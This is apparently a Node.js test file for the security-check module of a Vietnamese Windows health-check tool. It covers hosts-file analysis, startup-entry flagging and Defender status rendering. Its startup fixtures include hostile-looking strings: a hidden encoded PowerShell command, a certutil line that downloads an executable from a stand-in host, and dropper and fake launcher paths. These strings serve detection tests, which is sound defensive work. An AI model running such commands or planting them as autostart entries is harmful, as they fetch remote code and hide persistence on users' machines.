import test from 'node:test';
import assert from 'node:assert/strict';
import os from 'node:os';
import path from 'node:path';

import {
  analyzeHosts,
  analyzeStartupEntries,
  isOwnAutostartEntry,
  evaluateSecurity,
  formatDetectionResources,
  renderSecurityLines,
} from '../src/checks/security.js';
import { setColorEnabled, stripAnsi } from '../src/ui.js';

setColorEnabled(false);

const DAY = 86400000;

function baseReport(overrides = {}) {
  return {
    generatedAt: new Date().toISOString(),
    platform: process.platform,
    defender: {
      available: true,
      antivirusEnabled: true,
      realTimeProtectionEnabled: true,
      behaviorMonitorEnabled: true,
      signatureVersion: '1.467.133.0',
      signatureUpdatedAt: new Date(Date.now() - 3600 * 1000).toISOString(),
      quickScanAge: 0,
      fullScanAge: null,
    },
    threats: [],
    detections: [],
    avProducts: [{ name: 'Windows Defender', state: 0 }],
    firewall: [
      { name: 'Domain', enabled: true },
      { name: 'Private', enabled: true },
      { name: 'Public', enabled: true },
    ],
    startup: { available: true, total: 5, flags: [] },
    hosts: { available: true, lineCount: 1, entryCount: 0, samples: [], suspicious: [], suspiciousCount: 0 },
    ...overrides,
  };
}

test('analyzeHosts bỏ qua chú thích, localhost và phát hiện ánh xạ đáng ngờ', () => {
  const content = [
    '# File hosts thử nghiệm',
    '127.0.0.1 localhost',
    '::1 localhost',
    '',
    '127.0.0.1 update.microsoft.com',
    '0.0.0.0 www.windowsupdate.com',
    '192.168.1.10 facebook.com # chặn mạng xã hội',
    '10.0.0.5 printer.lan',
  ].join('\r\n');
  const result = analyzeHosts(content);
  assert.equal(result.available, true);
  assert.equal(result.lineCount, 6);
  assert.equal(result.entryCount, 4);
  assert.equal(result.suspiciousCount, 4);
  assert.equal(result.suspicious[0].line, 5);
  assert.match(result.suspicious[0].reason, /cập nhật\/bảo mật/);
  assert.equal(result.suspicious.find((s) => s.host === 'facebook.com').ip, '192.168.1.10');
  assert.match(result.suspicious.find((s) => s.host === 'printer.lan').reason, /không phải localhost/);
});

test('analyzeHosts với nội dung rỗng hoặc không hợp lệ không ném lỗi', () => {
  for (const input of ['', null, undefined]) {
    const result = analyzeHosts(input);
    assert.equal(result.entryCount, 0);
    assert.equal(result.suspiciousCount, 0);
    assert.deepEqual(result.suspicious, []);
  }
});

test('analyzeStartupEntries phát hiện mẫu hành vi đáng ngờ và bỏ qua ứng dụng bình thường', () => {
  const entries = [
    { Location: 'HKCU Run', Name: 'Updater', Command: 'powershell.exe -NoP -W Hidden -Enc SQBFAFgA' },
    { Location: 'HKLM Run', Name: 'GoodApp', Command: '"C:\\Program Files\\Good\\app.exe" --startup' },
    { Location: 'Startup', Name: 'TempRun', Command: 'C:\\Users\\me\\AppData\\Local\\Temp\\dropper.exe' },
    { Location: 'Startup', Name: 'ChromeUpdater', Command: 'C:\\Users\\me\\AppData\\Local\\Temp\\setup.exe' },
    { Location: 'HKCU Run', Name: 'Cert', Command: 'certutil.exe -urlcache -split -f http://example.test/a.exe' },
    { Location: 'HKLM Run', Name: 'Empty', Command: '' },
  ];
  const { total, flags } = analyzeStartupEntries(entries);
  assert.equal(total, 6);
  assert.equal(flags.length, 3);
  assert.deepEqual(flags.map((f) => f.name).sort(), ['Cert', 'TempRun', 'Updater']);
  assert.match(flags.find((f) => f.name === 'Updater').reasons.join(' '), /PowerShell/);
  assert.match(flags.find((f) => f.name === 'TempRun').reasons.join(' '), /thư mục tạm/);
  assert.match(flags.find((f) => f.name === 'Cert').reasons.join(' '), /công cụ hệ thống/);
});

test('analyzeStartupEntries bỏ qua mục tự khởi động của chính kiem-tra nhưng vẫn bắt mục giả mạo', () => {
  const ownCommand = 'wscript.exe //B //NoLogo "C:\\Users\\me\\AppData\\Local\\kiem-tra-may-tinh\\launcher.vbs"';
  const { total, flags } = analyzeStartupEntries([
    { Location: 'HKCU Run', Name: 'kiem-tra-may-tinh', Command: ownCommand },
  ]);
  assert.equal(total, 1);
  assert.equal(flags.length, 0);

  // Tên giống nhưng trỏ tới tệp khác trong AppData vẫn bị cảnh báo.
  const fake = analyzeStartupEntries([
    { Location: 'HKCU Run', Name: 'kiem-tra-may-tinh', Command: 'wscript.exe "C:\\Users\\me\\AppData\\Local\\evil\\launcher.vbs"' },
    { Location: 'HKCU Run', Name: 'evil-script', Command: ownCommand },
  ]);
  assert.equal(fake.flags.length, 2);

  // Thư mục dữ liệu tuỳ chỉnh (KIEM_TRA_HOME) cũng được nhận đúng launcher của công cụ.
  const custom = path.join(os.tmpdir(), 'kt-custom', 'launcher.vbs');
  const customCommand = `wscript.exe //B //NoLogo "${custom}"`;
  assert.equal(isOwnAutostartEntry('kiem-tra-may-tinh', customCommand, custom), true);
  assert.equal(
    isOwnAutostartEntry('kiem-tra-may-tinh', customCommand, path.join(os.tmpdir(), 'khac', 'launcher.vbs')),
    false,
  );
});

test('analyzeStartupEntries chấp nhận mảng rỗng hoặc dữ liệu sai kiểu', () => {
  assert.deepEqual(analyzeStartupEntries(), { total: 0, flags: [] });
  assert.deepEqual(analyzeStartupEntries(null), { total: 0, flags: [] });
  assert.deepEqual(analyzeStartupEntries('abc'), { total: 0, flags: [] });
});

test('evaluateSecurity: trạng thái sạch cho kết luận clean', () => {
  const result = evaluateSecurity(baseReport());
  assert.equal(result.verdict, 'clean');
  assert.equal(result.activeThreats.length, 0);
  assert.equal(result.unresolvedDetections.length, 0);
  assert.ok(result.issues.some((i) => i.level === 'ok' && /Bảo vệ thời gian thực/.test(i.text)));
  assert.ok(!result.issues.some((i) => i.level === 'danger' || i.level === 'warning'));
});

test('evaluateSecurity: mối đe dọa đang hoạt động và lần phát hiện chưa xử lý là danger', () => {
  const report = baseReport({
    threats: [
      { threatId: 1, name: 'Trojan:Win32/Test', severity: 4, isActive: true, didExecute: true },
      { threatId: 2, name: 'OldThreat', severity: 2, isActive: false, didExecute: false },
    ],
    detections: [
      { threatId: 1, actionSuccess: false, statusChangeTime: null },
      { threatId: 2, actionSuccess: true, statusChangeTime: null },
    ],
  });
  const result = evaluateSecurity(report);
  assert.equal(result.verdict, 'danger');
  assert.equal(result.activeThreats.length, 1);
  assert.equal(result.unresolvedDetections.length, 1);
  assert.ok(result.issues.some((i) => i.level === 'danger' && /Trojan:Win32\/Test/.test(i.text)));
  assert.ok(result.issues.some((i) => i.level === 'warning' && /chưa xử lý thành công/.test(i.text)));
});

test('evaluateSecurity: Defender tắt hoặc bảo vệ thời gian thực tắt', () => {
  const report = baseReport();
  report.defender = { ...report.defender, antivirusEnabled: false, realTimeProtectionEnabled: false };
  const result = evaluateSecurity(report);
  assert.equal(result.verdict, 'danger');
  assert.ok(result.issues.some((i) => i.level === 'danger' && /AntivirusEnabled = false/.test(i.text)));
  assert.ok(result.issues.some((i) => i.level === 'warning' && /thời gian thực/.test(i.text)));
});

test('evaluateSecurity: cảnh báo khi chữ ký cũ, tường lửa tắt, startup có flags, hosts đáng ngờ', () => {
  const oldSig = baseReport();
  oldSig.defender = { ...oldSig.defender, signatureUpdatedAt: new Date(Date.now() - 12 * DAY).toISOString() };
  const sigResult = evaluateSecurity(oldSig);
  assert.equal(sigResult.verdict, 'attention');
  assert.ok(sigResult.issues.some((i) => i.level === 'warning' && /Chữ ký virus đã cũ/.test(i.text)));

  const fwReport = baseReport({ firewall: [{ name: 'Public', enabled: false }] });
  assert.ok(evaluateSecurity(fwReport).issues.some((i) => i.level === 'warning' && /Public/.test(i.text)));

  const startupReport = baseReport({
    startup: { available: true, total: 3, flags: [{ name: 'Bad', command: 'x', reasons: ['lý do'] }] },
  });
  assert.ok(evaluateSecurity(startupReport).issues.some((i) => /1 mục khởi động/.test(i.text)));

  const hostsReport = baseReport({
    hosts: { available: true, entryCount: 2, suspicious: [{ host: 'x', ip: '1.2.3.4', reason: 'r', line: 3 }], suspiciousCount: 2 },
  });
  assert.ok(evaluateSecurity(hostsReport).issues.some((i) => i.level === 'warning' && /2 dòng/.test(i.text)));
});

test('evaluateSecurity: lịch sử phát hiện đã xử lý thành công không bị coi là nguy hiểm', () => {
  const report = baseReport({
    threats: [{ threatId: 9, name: 'Trojan:Win32/Old', severity: 4, isActive: false, didExecute: true }],
    detections: [{ threatId: 9, actionSuccess: true, statusChangeTime: null }],
  });
  const result = evaluateSecurity(report);
  assert.equal(result.verdict, 'clean');
  assert.equal(result.unresolvedDetections.length, 0);
  assert.ok(result.issues.some((i) => i.level === 'info' && /Lịch sử ghi nhận/.test(i.text)));
});

test('evaluateSecurity: không có dữ liệu Defender vẫn trả về cấu trúc hợp lệ', () => {
  const result = evaluateSecurity({ defender: { available: false }, threats: [], detections: [], firewall: [], startup: { total: 0, flags: [] }, hosts: { available: false } });
  assert.ok(['clean', 'attention', 'unknown'].includes(result.verdict));
  assert.ok(Array.isArray(result.issues));
  assert.equal(result.activeThreats.length, 0);
});

test('formatDetectionResources rút gọn tiền tố file:_/webfile:_ và khử trùng lặp', () => {
  assert.equal(formatDetectionResources(['file:_C:\\a.exe']), 'C:\\a.exe');
  assert.equal(
    formatDetectionResources(['file:_C:\\x.exe', 'webfile:_C:\\x.exe|https://example.test/payload']),
    'C:\\x.exe  ·  https://example.test/payload',
  );
  assert.equal(formatDetectionResources([]), '');
  assert.equal(formatDetectionResources(null), '');
  assert.equal(formatDetectionResources('abc'), '');
});

test('renderSecurityLines hiển thị kết luận, lịch sử phát hiện và ghi chú', () => {
  const report = baseReport({
    threats: [
      { threatId: 1, name: 'Trojan:Win32/Active', severity: 4, isActive: true, didExecute: false },
      { threatId: 2, name: 'Trojan:Win32/Old', severity: 4, isActive: false, didExecute: true },
    ],
    detections: [
      { threatId: 2, actionSuccess: true, initialDetectionTime: new Date().toISOString(), resources: ['file:_C:\\x.exe'] },
    ],
  });
  report.evaluation = evaluateSecurity(report);
  report.verdict = report.evaluation.verdict;
  report.issues = report.evaluation.issues;

  const text = stripAnsi(renderSecurityLines(report, { width: 96, interactive: true }).join('\n'));
  assert.match(text, /KIỂM TRA VIRUS & BẢO MẬT/);
  assert.match(text, /KẾT LUẬN\s+NGUY HIỂM/);
  assert.match(text, /Trojan:Win32\/Active/);
  assert.match(text, /ĐANG HOẠT ĐỘNG/);
  assert.match(text, /Trojan:Win32\/Old/);
  assert.match(text, /đã xử lý/);
  assert.match(text, /C:\\x\.exe/);
  assert.match(text, /Nhấn S để quét nhanh/);
  assert.match(text, /MỤC KHỞI ĐỘNG & FILE HOSTS/);

  const nonInteractive = stripAnsi(renderSecurityLines(report, { width: 96, interactive: false }).join('\n'));
  assert.doesNotMatch(nonInteractive, /Nhấn S để quét nhanh/);
});

test('renderSecurityLines chịu được báo cáo thiếu trường', () => {
  const text = stripAnsi(renderSecurityLines({ generatedAt: new Date().toISOString(), defender: { available: false }, evaluation: { verdict: 'unknown', issues: [] } }, { width: 60 }).join('\n'));
  assert.match(text, /CHƯA ĐỦ THÔNG TIN/);
  assert.match(text, /Không có mối đe dọa đang hoạt động/);
});
